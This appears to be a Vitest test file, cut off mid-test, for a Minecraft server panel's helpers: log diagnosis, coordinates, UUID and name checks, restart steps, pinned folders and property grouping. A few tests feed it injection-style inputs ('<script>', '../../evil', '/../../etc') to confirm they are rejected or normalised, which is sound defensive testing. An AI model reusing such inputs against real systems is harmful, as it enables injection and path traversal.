import { describe, expect, it } from "vitest";
import { readFileSync } from "node:fs";
import { diagnoseLog, javaForClassVersion, offeredJavaFor, type Diagnosis } from "@/lib/log-diagnosis";
import { detectOom } from "@/lib/crash-diagnosis";
import { MAX_COORD, formatCoord, netherToOverworld, overworldToNether, parseCoord } from "@/lib/coords";
import { HEAD_HOST, compactUuid, formatUuid, isValidMcName, skinHeadUrl } from "@/lib/player-lookup";
import { MAX_WARNING_SECONDS, MIN_WARNING_SECONDS, clampWarning, restartSteps } from "@/lib/restart-plan";
import { MAX_PINS, defaultPins, isPinned, normalizePinPath, parseStoredPins, pinsKey, sanitizePins, togglePin } from "@/lib/pins";
import { snapshotName } from "@/lib/snapshot-name";
import { CATEGORY_LABELS, categoryOf, groupProperties, isLockedProperty } from "@/lib/property-categories";
import { EDITABLE_PROPERTIES } from "@/lib/properties";
import { envBadge, mapProject } from "@/lib/addon-catalog";
import { TOOLS, TOOL_IDS } from "@/components/panel/tools";
import { TOOL_ICONS } from "@/components/panel/icons";

const ids = (d: Diagnosis[]) => d.map((x) => x.id);
const find = (d: Diagnosis[], id: string) => d.find((x) => x.id === id);

describe("log diagnosis: Java version", () => {
  it("maps class file versions to Java releases", () => {
    expect(javaForClassVersion(52)).toBe(8);
    expect(javaForClassVersion(55)).toBe(11);
    expect(javaForClassVersion(61)).toBe(17);
    expect(javaForClassVersion(65)).toBe(21);
    expect(javaForClassVersion(69)).toBe(25);
    expect(javaForClassVersion(44)).toBeNull();
    expect(javaForClassVersion(Number.NaN)).toBeNull();
    expect(javaForClassVersion(52.5)).toBeNull();
  });
  it("picks the smallest Java we offer that is new enough", () => {
    expect(offeredJavaFor(8)).toBe(8);
    expect(offeredJavaFor(11)).toBe(17);
    expect(offeredJavaFor(17)).toBe(17);
    expect(offeredJavaFor(18)).toBe(21);
    expect(offeredJavaFor(25)).toBe(25);
    expect(offeredJavaFor(26)).toBeNull();
  });
  it("reads the required version from UnsupportedClassVersionError and points at the Java tool", () => {
    const d = diagnoseLog([
      "[12:00:00] [main/ERROR]: java.lang.UnsupportedClassVersionError: net/minecraft/server/Main has been compiled by a more recent version of the Java Runtime (class file version 65.0), this version of the Java Runtime only recognizes class file versions up to 61.0",
    ]);
    const j = find(d, "java-version")!;
    expect(j.severity).toBe("bad");
    expect(j.title).toContain("Java 21");
    expect(j.fix).toMatchObject({ tool: "java", action: "setJava", value: "21" });
  });
  it("does not mistake the runtime's own 'up to 61.0' for the requirement", () => {
    const j = find(diagnoseLog(["UnsupportedClassVersionError: X (class file version 61.0), this version only recognizes class file versions up to 52.0"]), "java-version")!;
    expect(j.fix?.value).toBe("17");
  });
  it("handles the old 'Unsupported major.minor version' wording", () => {
    const j = find(diagnoseLog(["java.lang.UnsupportedClassVersionError: Plugin : Unsupported major.minor version 52.0"]), "java-version")!;
    expect(j.fix?.value).toBe("8");
    expect(j.title).toContain("Java 8");
  });
  it("takes the highest requirement when several plugins complain", () => {
    const j = find(diagnoseLog(["UnsupportedClassVersionError: A (class file version 61.0)", "UnsupportedClassVersionError: B (class file version 65.0)"]), "java-version")!;
    expect(j.fix?.value).toBe("21");
  });
  it("rounds an unoffered Java (11) up to the next one we have", () => {
    const j = find(diagnoseLog(["UnsupportedClassVersionError: A (class file version 55.0)"]), "java-version")!;
    expect(j.fix?.value).toBe("17");
    expect(j.fix?.label).toContain("17");
  });
  it("Java 25 (class 69) is offered", () => {
    expect(find(diagnoseLog(["UnsupportedClassVersionError: A (class file version 69.0)"]), "java-version")!.fix?.value).toBe("25");
  });
  it("no fix value when the required Java is newer than anything we offer", () => {
    const j = find(diagnoseLog(["UnsupportedClassVersionError: A (class file version 70.0)"]), "java-version")!;
    expect(j.fix).toBeUndefined();
    expect(j.detail).toContain("Java 26");
  });
  it("without a number it still reports and opens the Java tool", () => {
    const j = find(diagnoseLog(["java.lang.UnsupportedClassVersionError: something"]), "java-version")!;
    expect(j.fix).toMatchObject({ tool: "java", action: "setJava" });
    expect(j.fix?.value).toBeUndefined();
  });
});

describe("log diagnosis: other detectors", () => {
  it("out of memory, reusing detectOom from crash-diagnosis", () => {
    const lines = ["Exception in thread \"Server thread\" java.lang.OutOfMemoryError: Java heap space"];
    expect(detectOom(lines)).toBe(true);
    const o = find(diagnoseLog(lines), "oom")!;
    expect(o.severity).toBe("bad");
    expect(o.fix).toMatchObject({ tool: "billing", action: "openBilling" });
  });
  it("detects native 'Cannot allocate memory' and GC overhead as OOM", () => {
    expect(ids(diagnoseLog(["java.lang.OutOfMemoryError: GC overhead limit exceeded"]))).toContain("oom");
    expect(ids(diagnoseLog(["os::commit_memory failed; error='Cannot allocate memory' (errno=12)"]))).toContain("oom");
  });
  it("port in use: all the usual wordings, no port number leaked, no fix button", () => {
    for (const line of [
      "java.net.BindException: Address already in use",
      "**** FAILED TO BIND TO PORT!",
      "The exception was: java.net.BindException: Address already in use: bind",
      "Perhaps a server is already running on that port?",
    ]) {
      const p = find(diagnoseLog([line]), "port-in-use")!;
      expect(p, line).toBeTruthy();
      expect(p.severity).toBe("bad");
      expect(p.fix).toBeUndefined();
    }
    expect(JSON.stringify(diagnoseLog(["FAILED TO BIND TO PORT! 25565"]))).not.toMatch(/25565/);
  });
  it("EULA: both vanilla messages offer the one-click accept", () => {
    for (const line of [
      "[Server thread/INFO]: You need to agree to the EULA in order to run the server. Go to eula.txt for more info.",
      "[main/WARN]: Failed to load eula.txt",
      "eula=false",
    ]) {
      const e = find(diagnoseLog([line]), "eula")!;
      expect(e, line).toBeTruthy();
      expect(e.fix).toMatchObject({ tool: "files", action: "acceptEula" });
    }
  });
  it("does not flag the EULA for a normal start", () => {
    expect(find(diagnoseLog(["[Server thread/INFO]: Done (3.2s)! For help, type \"help\""]), "eula")).toBeUndefined();
  });
  it("missing dependency: Bukkit UnknownDependencyException and 'Unknown dependency'", () => {
    const d = diagnoseLog([
      "[ERROR] Could not load 'plugins/Foo.jar' in folder 'plugins'",
      "org.bukkit.plugin.UnknownDependencyException: Vault",
      "Unknown dependency Vault. Please download and install Vault to run this plugin.",
    ]);
    const m = find(d, "missing-dependency")!;
    expect(m.title).toBe("Missing dependency: Vault");
    expect(m.fix).toMatchObject({ tool: "plugins", action: "openPlugins" });
  });
  it("missing dependency: 'Unknown/missing dependency plugins: [A, B]' lists both once", () => {
    const m = find(diagnoseLog(["Unknown/missing dependency plugins: [Vault, PlaceholderAPI, Vault]"]), "missing-dependency")!;
    expect(m.title).toBe("Missing dependencies: Vault, PlaceholderAPI");
  });
  it("missing dependency: Fabric 'requires ... which is missing'", () => {
    const m = find(diagnoseLog(["Mod 'Lithium' (lithium) 0.11 requires any version of fabric-api, which is missing!", "requires version 0.5.0 or later of cloth-config, which is missing!"]), "missing-dependency")!;
    expect(m.title).toContain("fabric-api");
    expect(m.title).toContain("cloth-config");
  });
  it("missing dependency: 'requires X but Y is not installed'", () => {
    const m = find(diagnoseLog(["Mod A requires mod geckolib but geckolib is not installed"]), "missing-dependency")!;
    expect(m.title).toBe("Missing dependency: geckolib");
  });
  it("missing dependency: Forge MISSING marker and the 'Missing mods' header", () => {
    expect(find(diagnoseLog(["Mod ID: 'architectury', Requested by: 'jei', Expected range: '[9,)', Actual version: '[MISSING]'"]), "missing-dependency")!.title).toContain("architectury");
    const header = find(diagnoseLog(["Missing mods:"]), "missing-dependency")!;
    expect(header.title).toBe("A plugin or mod is missing something it depends on");
    expect(find(diagnoseLog(["Missing mods: Create, Flywheel"]), "missing-dependency")!.title).toContain("Create, Flywheel");
  });
  it("missing dependency: caps the list and rejects path-like names", () => {
    const many = find(diagnoseLog(["Unknown/missing dependency plugins: [A1, B2, C3, D4, E5, F6, G7]"]), "missing-dependency")!;
    expect(many.title).toBe("Missing dependencies: A1, B2, C3, D4, E5 and 2 more");
    const dirty = find(diagnoseLog(["Unknown/missing dependency plugins: [/home/mc/secret/Vault.jar]"]), "missing-dependency")!;
    expect(dirty.title).not.toContain("/home");
  });
  it("tick lag: counts every line and reports the worst delay", () => {
    const line = (ms: number) => `[Server thread/WARN]: Can't keep up! Is the server overloaded? Running ${ms}ms or ${Math.round(ms / 50)} ticks behind`;
    const one = find(diagnoseLog([line(2100)]), "tick-lag")!;
    expect(one.severity).toBe("info");
    expect(one.title).toBe("The server fell behind once");
    expect(one.fix).toBeUndefined();
    const few = find(diagnoseLog([line(2100), line(5000), line(3000)]), "tick-lag")!;
    expect(few.severity).toBe("warn");
    expect(few.title).toBe("The server fell behind 3 times");
    expect(few.detail).toContain("5,000 ms");
    expect(few.fix).toMatchObject({ tool: "profiler" });
    const lots = find(diagnoseLog(Array.from({ length: 25 }, () => line(100))), "tick-lag")!;
    expect(lots.severity).toBe("bad");
    expect(lots.title).toBe("The server fell behind 25 times");
  });
  it("NoClassDefFoundError names the class and sends to plugins", () => {
    const n = find(diagnoseLog(["Caused by: java.lang.NoClassDefFoundError: net/kyori/adventure/text/Component", "java.lang.NoClassDefFoundError: net/kyori/adventure/text/Component"]), "no-class-def")!;
    expect(n.detail).toContain("net/kyori/adventure/text/Component");
    expect(n.detail.match(/net\/kyori/g)).toHaveLength(1);
    expect(n.fix).toMatchObject({ tool: "plugins" });
  });
  it("NoClassDefFoundError with a path-like name is reported without the name", () => {
    const n = find(diagnoseLog(["java.lang.NoClassDefFoundError: /home/mc/server/lib/Foo"]), "no-class-def")!;
    expect(n.detail).not.toContain("/home");
  });
  it("corrupt level.dat: direct, and the gzip error that follows it", () => {
    expect(ids(diagnoseLog(["[Server thread/ERROR]: Failed to read level.dat, world may be corrupt"]))).toContain("world-corrupt");
    expect(ids(diagnoseLog(["Exception reading level.dat", "java.util.zip.ZipException: Not in GZIP format"]))).toContain("world-corrupt");
    expect(ids(diagnoseLog(["Loading level.dat", "x", "x", "x", "x", "x", "x", "java.util.zip.ZipException: Not in GZIP format"]))).not.toContain("world-corrupt");
    const w = find(diagnoseLog(["Failed to load level"]), "world-corrupt")!;
    expect(w.fix).toMatchObject({ tool: "backups" });
  });
  it("a healthy log has nothing to report", () => {
    expect(
      diagnoseLog([
        "[Server thread/INFO]: Starting minecraft server version 1.21.1",
        "[Server thread/INFO]: Loading level.dat",
        "[Server thread/INFO]: Done (4.1s)! For help, type \"help\"",
        "[Server thread/INFO]: <Steve> hello",
      ]),
    ).toEqual([]);
    expect(diagnoseLog([])).toEqual([]);
  });
});

describe("log diagnosis: output rules", () => {
  it("orders by severity (bad, warn, info) and keeps detection order inside a level", () => {
    const line = "Can't keep up! Is the server overloaded? Running 1000ms or 20 ticks behind";
    const d = diagnoseLog([line, "Address already in use", line, line, "java.lang.OutOfMemoryError: Java heap space", line]);
    expect(ids(d)).toEqual(["oom", "port-in-use", "tick-lag"]);
    expect(d.map((x) => x.severity)).toEqual(["bad", "bad", "warn"]);
    const info = diagnoseLog([line, "Address already in use"]);
    expect(info.map((x) => x.severity)).toEqual(["bad", "info"]);
  });
  it("every id appears at most once however often it repeats", () => {
    const d = diagnoseLog(Array.from({ length: 50 }, () => "java.lang.OutOfMemoryError: Java heap space"));
    expect(ids(d)).toEqual(["oom"]);
  });
  it("never echoes host paths from the log", () => {
    const d = diagnoseLog([
      "java.lang.NoClassDefFoundError: com/example/Foo (wrong name: /srv/crafty/servers/abc/plugins/Foo.jar)",
      "Could not load '/var/lib/panel/servers/xyz/plugins/Bar.jar': Unknown dependency Vault",
      "Failed to read /data/servers/9f/world/level.dat",
      "java.net.BindException: Address already in use on 10.0.0.5:25565 at /opt/panel/run",
      "Exception in thread main java.lang.OutOfMemoryError at C:\\Users\\mc\\server\\paper.jar",
    ]);
    const text = JSON.stringify(d);
    expect(d.length).toBeGreaterThan(3);
    for (const bad of ["/srv", "/var/lib", "/data/servers", "/opt/panel", "C:\\\\", "10.0.0.5", "crafty", "xyz"]) expect(text).not.toContain(bad);
  });
  it("tolerates junk input and very long lines", () => {
    expect(() => diagnoseLog(["", "\u0000\u0001", "x".repeat(100_000), undefined as unknown as string])).not.toThrow();
    expect(diagnoseLog(["x".repeat(100_000)])).toEqual([]);
  });
  it("only looks at the newest 3000 lines", () => {
    const old = ["java.lang.OutOfMemoryError: Java heap space"];
    const filler = Array.from({ length: 3000 }, () => "[INFO] fine");
    expect(ids(diagnoseLog([...old, ...filler]))).toEqual([]);
    expect(ids(diagnoseLog([...filler, ...old]))).toEqual(["oom"]);
  });
  it("every fix points at a real panel tool", () => {
    const lines = [
      "UnsupportedClassVersionError (class file version 65.0)", "java.lang.OutOfMemoryError: Java heap space", "agree to the EULA", "Unknown dependency Vault",
      "java.lang.NoClassDefFoundError: a/B", "Failed to read level.dat", "Can't keep up! Is the server overloaded? Running 1000ms or 20 ticks behind", "Can't keep up!", "Can't keep up!",
    ];
    for (const d of diagnoseLog(lines)) {
      expect(["bad", "warn", "info"]).toContain(d.severity);
      expect(d.title.length).toBeGreaterThan(5);
      expect(d.detail.length).toBeGreaterThan(20);
      if (d.fix) expect(TOOL_IDS as readonly string[]).toContain(d.fix.tool);
    }
  });
});

describe("coords", () => {
  it("Overworld -> Nether divides by 8 and floors", () => {
    expect(overworldToNether(800, 1600)).toEqual({ x: 100, z: 200 });
    expect(overworldToNether(7, 15)).toEqual({ x: 0, z: 1 });
    expect(overworldToNether(8, 8)).toEqual({ x: 1, z: 1 });
    expect(overworldToNether(0, 0)).toEqual({ x: 0, z: 0 });
  });
  it("floors toward minus infinity for negatives", () => {
    expect(overworldToNether(-1, -8)).toEqual({ x: -1, z: -1 });
    expect(overworldToNether(-9, -16)).toEqual({ x: -2, z: -2 });
    expect(overworldToNether(-800, 1600)).toEqual({ x: -100, z: 200 });
  });
  it("never returns -0", () => {
    expect(Object.is(overworldToNether(-0, -0).x, 0)).toBe(true);
    expect(Object.is(netherToOverworld(-0, -0).z, 0)).toBe(true);
  });
  it("Nether -> Overworld multiplies by 8", () => {
    expect(netherToOverworld(100, -25)).toEqual({ x: 800, z: -200 });
    expect(netherToOverworld(0, 1)).toEqual({ x: 0, z: 8 });
    expect(netherToOverworld(-1, -1)).toEqual({ x: -8, z: -8 });
    expect(netherToOverworld(1.5, -0.5)).toEqual({ x: 12, z: -4 });
  });
  it("y passes through unchanged and is left out when not given", () => {
    expect(overworldToNether(80, 160, 64)).toEqual({ x: 10, y: 64, z: 20 });
    expect(netherToOverworld(10, 20, -12)).toEqual({ x: 80, y: -12, z: 160 });
    expect("y" in overworldToNether(80, 160)).toBe(false);
  });
  it("a Nether round trip lands in the same 8x8 block", () => {
    for (const [x, z] of [[123, -457], [-1, 0], [0, 7], [-64, 64]]) {
      const back = netherToOverworld(overworldToNether(x, z).x, overworldToNether(x, z).z);
      expect(back.x).toBeLessThanOrEqual(x);
      expect(x - back.x).toBeLessThan(8);
      expect(back.z).toBeLessThanOrEqual(z);
      expect(z - back.z).toBeLessThan(8);
    }
  });
  it("parseCoord accepts numbers only, inside the world border", () => {
    expect(parseCoord("12")).toBe(12);
    expect(parseCoord(" -120 ")).toBe(-120);
    expect(parseCoord("3.5")).toBe(3.5);
    expect(parseCoord("")).toBeNull();
    expect(parseCoord("abc")).toBeNull();
    expect(parseCoord("1e5")).toBeNull();
    expect(parseCoord("--1")).toBeNull();
    expect(parseCoord("12px")).toBeNull();
    expect(parseCoord(String(MAX_COORD))).toBe(MAX_COORD);
    expect(parseCoord(String(MAX_COORD + 1))).toBeNull();
    expect(parseCoord("-" + (MAX_COORD + 1))).toBeNull();
  });
  it("formatCoord prints x, y, z or x, z", () => {
    expect(formatCoord({ x: 1, z: 3 })).toBe("1, 3");
    expect(formatCoord({ x: 1, y: 2, z: 3 })).toBe("1, 2, 3");
    expect(formatCoord({ x: -1, y: 0, z: -3 })).toBe("-1, 0, -3");
  });
});

describe("player lookup helpers", () => {
  it("isValidMcName", () => {
    for (const ok of ["Notch", "jeb_", "a1", "Player_123", "a".repeat(16)]) expect(isValidMcName(ok), ok).toBe(true);
    for (const bad of ["", "a", "a".repeat(17), "has space", "dash-ed", "../x", "name\n", "émile", "<script>"]) expect(isValidMcName(bad), bad).toBe(false);
  });
  it("formatUuid dashes 32 hex and normalises case", () => {
    expect(formatUuid("069a79f444e94726a5befca90e38aaf5")).toBe("069a79f4-44e9-4726-a5be-fca90e38aaf5");
    expect(formatUuid("069A79F444E94726A5BEFCA90E38AAF5")).toBe("069a79f4-44e9-4726-a5be-fca90e38aaf5");
    expect(formatUuid("069a79f4-44e9-4726-a5be-fca90e38aaf5")).toBe("069a79f4-44e9-4726-a5be-fca90e38aaf5");
  });
  it("formatUuid rejects anything that is not a UUID", () => {
    for (const bad of ["", "xyz", "069a79f444e94726a5befca90e38aaf", "069a79f444e94726a5befca90e38aaf55", "069a79f444e94726a5befca90e38aafg", "069a79f4-44e9-4726-a5be-fca90e38aaf"]) expect(formatUuid(bad), bad).toBeNull();
  });
  it("compactUuid strips dashes", () => {
    expect(compactUuid("069a79f4-44e9-4726-a5be-fca90e38aaf5")).toBe("069a79f444e94726a5befca90e38aaf5");
    expect(compactUuid("nope")).toBeNull();
  });
  it("skinHeadUrl uses the single head host, undashed, with a clamped size", () => {
    expect(HEAD_HOST).toBe("https://mc-heads.net/avatar");
    expect(skinHeadUrl("069a79f4-44e9-4726-a5be-fca90e38aaf5")).toBe("https://mc-heads.net/avatar/069a79f444e94726a5befca90e38aaf5/64");
    expect(skinHeadUrl("069a79f444e94726a5befca90e38aaf5", 32)).toMatch(/\/32$/);
    expect(skinHeadUrl("069a79f444e94726a5befca90e38aaf5", 9999)).toMatch(/\/256$/);
    expect(skinHeadUrl("069a79f444e94726a5befca90e38aaf5", 1)).toMatch(/\/16$/);
    expect(skinHeadUrl("069a79f444e94726a5befca90e38aaf5", Number.NaN)).toMatch(/\/64$/);
  });
  it("skinHeadUrl refuses anything but a UUID (no URL injection)", () => {
    expect(skinHeadUrl("../../evil")).toBeNull();
    expect(skinHeadUrl("Notch")).toBeNull();
    expect(skinHeadUrl("")).toBeNull();
  });
});

describe("restart plan", () => {
  it("default 30 seconds: warnings at 30, 15, 10, 5 left, then save-all", () => {
    expect(restartSteps(30)).toEqual([
      { atSeconds: 0, command: "say Server restarting in 30 seconds" },
      { atSeconds: 15, command: "say Server restarting in 15 seconds" },
      { atSeconds: 20, command: "say Server restarting in 10 seconds" },
      { atSeconds: 25, command: "say Server restarting in 5 seconds" },
      { atSeconds: 30, command: "save-all" },
    ]);
  });
  it("60 seconds", () => {
    expect(restartSteps(60).map((s) => s.atSeconds)).toEqual([0, 30, 50, 55, 60]);
    expect(restartSteps(60)[1].command).toBe("say Server restarting in 30 seconds");
  });
  it("short countdowns never repeat a warning", () => {
    expect(restartSteps(10).map((s) => s.command)).toEqual(["say Server restarting in 10 seconds", "say Server restarting in 5 seconds", "save-all"]);
    expect(restartSteps(5).map((s) => s.command)).toEqual(["say Server restarting in 5 seconds", "save-all"]);
    expect(restartSteps(20).map((s) => s.atSeconds)).toEqual([0, 10, 15, 20]);
  });
  it("steps are in time order, start at 0 and end with save-all at the full time", () => {
    for (const n of [5, 6, 7, 9, 10, 11, 15, 17, 30, 45, 60, 90, 120, 300]) {
      const steps = restartSteps(n);
      expect(steps[0].atSeconds, String(n)).toBe(0);
      expect(steps[steps.length - 1]).toEqual({ atSeconds: n, command: "save-all" });
      expect(steps.map((s) => s.atSeconds)).toEqual([...steps.map((s) => s.atSeconds)].sort((a, b) => a - b));
      expect(new Set(steps.map((s) => s.command)).size).toBe(steps.length);
      for (const s of steps.slice(0, -1)) expect(s.atSeconds).toBeLessThan(n);
    }
  });
  it("clamps the warning window", () => {
    expect(clampWarning(1)).toBe(MIN_WARNING_SECONDS);
    expect(clampWarning(-30)).toBe(MIN_WARNING_SECONDS);
    expect(clampWarning(10_000)).toBe(MAX_WARNING_SECONDS);
    expect(clampWarning(30.9)).toBe(30);
    expect(clampWarning("45")).toBe(45);
    expect(clampWarning(Number.NaN)).toBe(30);
    expect(clampWarning(undefined)).toBe(30);
    expect(clampWarning("soon")).toBe(30);
    expect(clampWarning(Infinity)).toBe(30);
  });
  it("restartSteps clamps too", () => {
    expect(restartSteps(1)[restartSteps(1).length - 1].atSeconds).toBe(MIN_WARNING_SECONDS);
    expect(restartSteps(99_999)[restartSteps(99_999).length - 1].atSeconds).toBe(MAX_WARNING_SECONDS);
  });
  it("only sends say and save-all (nothing a player could inject)", () => {
    for (const s of restartSteps(120)) expect(s.command).toMatch(/^(say Server restarting in \d+ seconds|save-all)$/);
  });
});

describe("pins", () => {
  it("normalizePinPath", () => {
    expect(normalizePinPath("plugins/")).toBe("/plugins");
    expect(normalizePinPath("/plugins")).toBe("/plugins");
    expect(normalizePinPath("//a//b/./c/")).toBe("/a/b/c");
    expect(normalizePinPath("\\world\\region")).toBe("/world/region");
    expect(normalizePinPath("/a/b/../c")).toBe("/a/c");
    expect(normalizePinPath("/../../etc")).toBe("/etc");
  });
  it("normalizePinPath rejects the root and junk", () => {
    for (const bad of ["", "/", ".", "..", "/a/..", "bad\u0000name", "a\nb"]) expect(normalizePinPath(bad), JSON.stringify(bad)).toBeNull();
    expect(normalizePinPath("/" + "a".repeat(250))).toBeNull();
    expect(normalizePinPath(42 as unknown as string)).toBeNull();
  });
  it("togglePin adds, then removes", () => {
    const a = togglePin([], "plugins");
    expect(a).toEqual({ pins: ["/plugins"], pinned: true, changed: true });
    const b = togglePin(a.pins, "/plugins/");
    expect(b).toEqual({ pins: [], pinned: false, changed: true });
  });
  it("togglePin keeps order and dedupes spellings of the same folder", () => {
    let pins: string[] = [];
    for (const p of ["/world", "/plugins", "plugins"]) pins = togglePin(pins, p).pins; // third spelling unpins the second
    expect(pins).toEqual(["/world"]);
    expect(togglePin(pins, "/plugins/").pins).toEqual(["/world", "/plugins"]);
    expect(togglePin(["/a", "/b", "/c"], "/d").pins).toEqual(["/a", "/b", "/c", "/d"]);
    expect(togglePin(["/a", "/b", "/c"], "/b").pins).toEqual(["/a", "/c"]);
  });
  it("caps at 8 pins and says why", () => {
    let pins: string[] = [];
    for (let i = 0; i < MAX_PINS; i++) pins = togglePin(pins, `/f${i}`).pins;
    expect(pins).toHaveLength(8);
    const over = togglePin(pins, "/extra");
    expect(over).toMatchObject({ changed: false, pinned: false, reason: "full" });
    expect(over.pins).toEqual(pins);
    // unpinning still works when full
    expect(togglePin(pins, "/f0").pins).toHaveLength(7);
  });
  it("togglePin refuses the root", () => {
    expect(togglePin(["/a"], "/")).toMatchObject({ pins: ["/a"], changed: false, reason: "invalid" });
  });
  it("sanitizePins cleans, dedupes and caps stored data", () => {
    expect(sanitizePins(["plugins", "/plugins/", 5, null, "/", "mods"])).toEqual(["/plugins", "/mods"]);
    expect(sanitizePins("nope")).toEqual([]);
    expect(sanitizePins(null)).toEqual([]);
    expect(sanitizePins(Array.from({ length: 20 }, (_, i) => `/f${i}`))).toHaveLength(MAX_PINS);
  });
  it("isPinned compares normalised paths", () => {
    expect(isPinned(["/plugins"], "plugins/")).toBe(true);
    expect(isPinned(["/plugins"], "/mods")).toBe(false);
    expect(isPinned(["/plugins"], "/")).toBe(false);
  });
  it("defaultPins only offers folders that exist in the server root", () => {
    expect(defaultPins([])).toEqual([]);
    expect(defaultPins(["plugins", "world", "logs"])).toEqual(["/plugins", "/world"]);
    expect(defaultPins(["config", "mods", "world", "plugins", "crash-reports"])).toEqual(["/plugins", "/mods", "/world", "/config"]);
    expect(defaultPins(["Plugins", "WORLD"])).toEqual(["/plugins", "/world"]);
  });
  it("parseStoredPins: null when nothing usable is stored, [] when everything was unpinned", () => {
    expect(parseStoredPins(null)).toBeNull();
    expect(parseStoredPins("not json")).toBeNull();
    expect(parseStoredPins("{\"a\":1}")).toBeNull();
    expect(parseStoredPins("[]")).toEqual([]);
    expect(parseStoredPins("[\"plugins\",\"/world\",3]")).toEqual(["/plugins", "/world"]);
  });
  it("the storage key is per server", () => {
    expect(pinsKey("abc")).toBe("driftpvp.pins.abc");
    expect(pinsKey("abc")).not.toBe(pinsKey("abd"));
  });
  it("snapshotName is 'Before edit HH:MM' in Qatar time", () => {
    expect(snapshotName(new Date("2026-01-01T09:05:00Z"))).toBe("Before edit 12:05");
    expect(snapshotName(new Date("2026-01-01T21:30:00Z"))).toBe("Before edit 00:30");
    expect(snapshotName()).toMatch(/^Before edit \d\d:\d\d$/);
  });
});

describe("property categories", () => {
  it("puts the editable keys in the four sections", () => {
    expect(categoryOf("gamemode")).toBe("gameplay");
    expect(categoryOf("pvp")).toBe("gameplay");
    expect(categoryOf("allow-flight")).toBe("gameplay");
    expect(categoryOf("enable-command-block")).toBe("gameplay");
    expect(categoryOf("difficulty")).toBe("world");
    expect(categoryOf("hardcore")).toBe("world");
    expect(categoryOf("level-seed")).toBe("world");
    expect(categoryOf("spawn-protection")).toBe("world");
    expect(categoryOf("max-players")).toBe("network");
    expect(categoryOf("white-list")).toBe("network");
    expect(categoryOf("online-mode")).toBe("network");
    expect(categoryOf("motd")).toBe("network");
    expect(categoryOf("server-port")).toBe("network");
    expect(categoryOf("view-distance")).toBe("performance");
    expect(categoryOf("simulation-distance")).toBe("performance");
  });
  it("is case and space tolerant, and unknown keys fall into 'other'", () => {
    expect(categoryOf("  PVP ")).toBe("gameplay");
    expect(categoryOf("some-new-key")).toBe("other");
    expect(categoryOf("")).toBe("other");
  });
  it("every editable property has a real category (none fall into 'other')", () => {
    for (const f of EDITABLE_PROPERTIES) expect(categoryOf(f.key), f.key).not.toBe("other");
  });
  it("groupProperties orders sections, drops empty ones, keeps input order and drops duplicates", () => {
    const g = groupProperties(["view-distance", "pvp", "motd", "gamemode", "pvp", "difficulty", "mystery"]);
    expect(g.map((x) => x.id)).toEqual(["gameplay", "world", "network", "performance", "other"]);
    expect(g[0].keys).toEqual(["pvp", "gamemode"]);
    expect(g[4].keys).toEqual(["mystery"]);
    expect(g[0].label).toBe(CATEGORY_LABELS.gameplay);
    expect(groupProperties([])).toEqual([]);
    expect(groupProperties(["pvp"]).map((x) => x.id)).toEqual(["gameplay"]);
  });
  it("the editor's own keys produce exactly the four named sections", () => {
    const g = groupProperties(EDITABLE_PROPERTIES.map((f) => f.key));
    expect(g.map((x) => x.label)).toEqual(["Gameplay", "World & Difficulty", "Network & Whitelist", "Performance"]);
    expect(g.flatMap((x) => x.keys).sort()).toEqual(EDITABLE_PROPERTIES.map((f) => f.key).sort());
  });
  it("server-port and max-players are the locked keys", () => {
    expect(isLockedProperty("server-port")).toBe(true);
    expect(isLockedProperty(" MAX-PLAYERS ")).toBe(true);
    expect(isLockedProperty("pvp")).toBe(false);
  });
});

describe("addon environment badge", () => {
  it("server-only: server works, client unsupported", () => {
    expect(envBadge("unsupported", "required")?.label).toBe("Server-only");
    expect(envBadge("unsupported", "optional")?.label).toBe("Server-only");
    expect(envBadge("unsupported", "required")?.tone).toBe("server");
  });
  it("client & server: both sides used", () => {
    for (const c of ["required", "optional"]) for (const s of ["required", "optional"]) expect(envBadge(c, s)?.label, `${c}/${s}`).toBe("Client & server");
    expect(envBadge("required", "required")?.hint).toContain("must");
    expect(envBadge("optional", "required")?.hint).toContain("optionally");
  });
  it("no badge when the server can't run it or nothing is known", () => {
    expect(envBadge("required", "unsupported")).toBeNull();
    expect(envBadge("unsupported", "unsupported")).toBeNull();
    expect(envBadge(null, null)).toBeNull();
    expect(envBadge(undefined, undefined)).toBeNull();
    expect(envBadge("required", "unknown")).toBeNull();
    expect(envBadge("unknown", "required")).toBeNull();
    expect(envBadge("required", null)).toBeNull();
    expect(envBadge(null, "required")).toBeNull();
  });
  it("is case-insensitive", () => {
    expect(envBadge("UNSUPPORTED", "Required")?.label).toBe("Server-only");
  });
  it("mapProject carries both fields from Modrinth", () => {
    const p = mapProject({ slug: "luckperms", client_side: "optional", server_side: "required" });
    expect(p.clientSide).toBe("optional");
    expect(p.serverSide).toBe("required");
    expect(envBadge(p.clientSide, p.serverSide)?.label).toBe("Client & server");
    const bare = mapProject({ slug: "x" });
    expect(bare.clientSide).toBeUndefined();
    expect(bare.serverSide).toBeUndefined();
  });
});

describe("panel wiring", () => {
  const read = (p: string) => readFileSync(p, "utf8");
  it("registers the Minecraft Tools tool once, in the Server group, with an icon", () => {
    const defs = TOOLS.filter((t) => t.id === "mctools");
    expect(defs).toHaveLength(1);
    expect(defs[0]).toMatchObject({ label: "Minecraft Tools", group: "SERVER", icon: "Calculator" });
    expect(TOOL_ICONS.Calculator).toBeTruthy();
    expect(TOOL_IDS.filter((t) => t === "mctools")).toHaveLength(1);
    expect(TOOLS.map((t) => t.id).sort()).toEqual([...TOOL_IDS].sort());
  });
  it("the server panel renders it and passes the right permissions", () => {
    const src = read("src/components/panel/server-panel.tsx");
    expect(src).toContain('tool === "mctools"');
    expect(src).toContain("canLookup={perms.consoleView}");
    expect(src).toContain("canRestart={perms.power}");
  });
  it("the console has one Diagnose button and a pause toggle with a jump chip", () => {
    const src = read("src/components/panel/console-pro.tsx");
    expect(src.match(/data-testid="console-diagnose"/g)).toHaveLength(1);
    expect(src).toContain("DiagnoseCard");
    expect(src).toContain('data-testid="console-pause"');
    expect(src).toContain('t("panel.con.jump")');
    expect(src).not.toMatch(/title="Auto-scroll"/);
  });
  it("the file manager has one pinned row, no leftover jump list, and a snapshot button", () => {
    const src = read("src/components/server/file-manager.tsx");
    expect(src.match(/data-testid="pinned-row"/g)).toHaveLength(1);
    expect(src).not.toContain("Jump to:");
    expect(src).not.toContain("QUICK");
    expect(src).toContain("backupCreate(serverId, name)");
    expect(src).toContain("snapshotName()");
  });
  it("the properties editor has sections, a raw tab that writes through writeFile, and locked-key hints", () => {
    const ed = read("src/components/server/properties-editor.tsx");
    expect(ed).toContain("groupProperties");
    expect(ed).toContain("prop-locked-server-port");
    expect(ed).toContain("max-players-cap");
